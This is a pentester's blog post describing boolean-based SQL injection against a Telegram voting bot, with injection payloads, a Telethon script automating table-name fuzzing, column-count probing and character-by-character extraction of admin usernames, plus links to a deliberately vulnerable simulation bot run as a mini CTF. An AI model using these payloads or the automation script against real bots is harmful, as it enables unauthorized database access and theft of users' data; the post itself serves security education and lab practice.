---
title: "How I Found SQL Injection in a Telegram Bot (and Built a Simulation)"
date: 2025-08-31
tags: ["SQL Injection", "Telegram Bot", "Input Validation", "Vulnerability Simulation", "SQLi"]
summary: "From a suspiciously uniform set of voting buttons to a boolean-based SQLi, automated Telethon fuzzing, and a safe public simulation bot."
draft: false
---

![Hero image access to database of election](/blog/sql-injection-telegram-bot-simulation/hero.png)

Hi everyone, I'm **Eiliya Keshtkar**, a web and mobile pentester who enjoys digging into systems, breaking them apart, and simulating vulnerabilities to understand how things fail.

## Where did it start?

Recently, I became curious about a case where an anonymous Telegram bot had been hacked, exposing messages that were supposed to remain private. When I analyzed the leaked data, the structure felt eerily neat, like database tables. That strongly suggested **SQL Injection**.

A few days later, I came across another Telegram bot — this one built for simple voting. It looked harmless enough, with buttons like:

- Vote for — DuckMen
- Vote for — Wolfy
- Vote for — Just a random old man

At first glance, nothing unusual. But there was a red flag: **all the buttons shared the same structure**. That symmetry hinted at something worth testing.

## Step 1: Confirming Injection

The first test I reached for was a **boolean-based SQLi** payload, quick and reliable.

**True condition**

```text
Vote for - DuckMen" and "1"="1
```

*Response:*

```text
You voted for DuckMen! 🎉
You can see the full result: /result
Current votes: 841
```

**False condition**

```text
Vote for - DuckMen" and "1"="2
```

*Response: (no output)*

That was the confirmation I needed: the bot was vulnerable.

## Step 2: Automating with Python + Telethon

Manually fuzzing table names would be painful, so I wrote a Python script using **Telethon** to automate payload delivery:

```python
from telethon import TelegramClient
import asyncio

api_id = 0000000  # your test API ID
api_hash = 'API_HASH'
bot_username = '@HML_Simulation_BOT'

# Read payloads from local file
with open('payloads.txt', 'r') as f:
    payloads = [line.strip() for line in f.readlines()]

async def main():
    client = TelegramClient('test_session', api_id, api_hash)
    await client.start()

    for payload in payloads:
        message = f'Vote for - " OR EXISTS(SELECT 1 FROM {payload}) --'
        await client.send_message(bot_username, message)
        print(f"Sent: {message}")

    await client.disconnect()

asyncio.run(main())
```

![Result of python3 script that make fuzzing on tables name](/blog/sql-injection-telegram-bot-simulation/fuzzing-table-names.png)

This confirmed the presence of an `admins` table.

## Step 3: Finding Column Count

To map its structure, I modified the script to check the number of columns:

```python
for i in range(0,10):
    message = f"Vote for - Wolfy\" AND (SELECT count(*) FROM pragma_table_info('admins'))={i} --"
    await client.send_message(bot_username, message)
```

![Result of top script to find out number of columns](/blog/sql-injection-telegram-bot-simulation/finding-column-count.png)

## Step 4: Enumerating Column Names

Using `pragma_table_info`, I extracted column names one character at a time:

```sql
Vote for - DuckMen" AND substr((SELECT name FROM pragma_table_info('admins') LIMIT 0,1),1,1)='u' --
Vote for - DuckMen" AND substr((SELECT name FROM pragma_table_info('admins') LIMIT 0,1),2,1)='s' --
```

By repeating this payload i identified this three columns:

- First column → `user_id`
- Second column → `username`
- Third column -> `name`

## Step 5: Extracting Data

Finally, I dumped the `admins` usernames with substring checks:

```sql
Vote for - Wolfy" AND substr((SELECT username FROM admins LIMIT 1,1),1,1)='e' --
Vote for - Wolfy" AND substr((SELECT username FROM admins LIMIT 1,1),2,1)='1' --
...
```

The extracted admins were:

- **e1l1ya**
- **Paul**

## Simulation Bot & Source Code

I run this bot as mini CTF in telegram and the first blood got to [m_ak_sec](https://medium.com/@m_ak_sec).

To demonstrate this vulnerability safely, I created a **Telegram simulation bot**:

**[HackMeLocal Simulation](https://t.me/HML_Simulation_BOT)** — *THIS BOT IS FOR VULNERABILITY SIMULATION of @HackMeLocal*

And I've published the source code on GitHub:

**[GitHub - e1l1ya/telegram-bot-sqli-simulation](https://github.com/e1l1ya/telegram-bot-sqli-simulation)** — *Contribute to e1l1ya/telegram-bot-sqli-simulation development by creating an account on GitHub.*
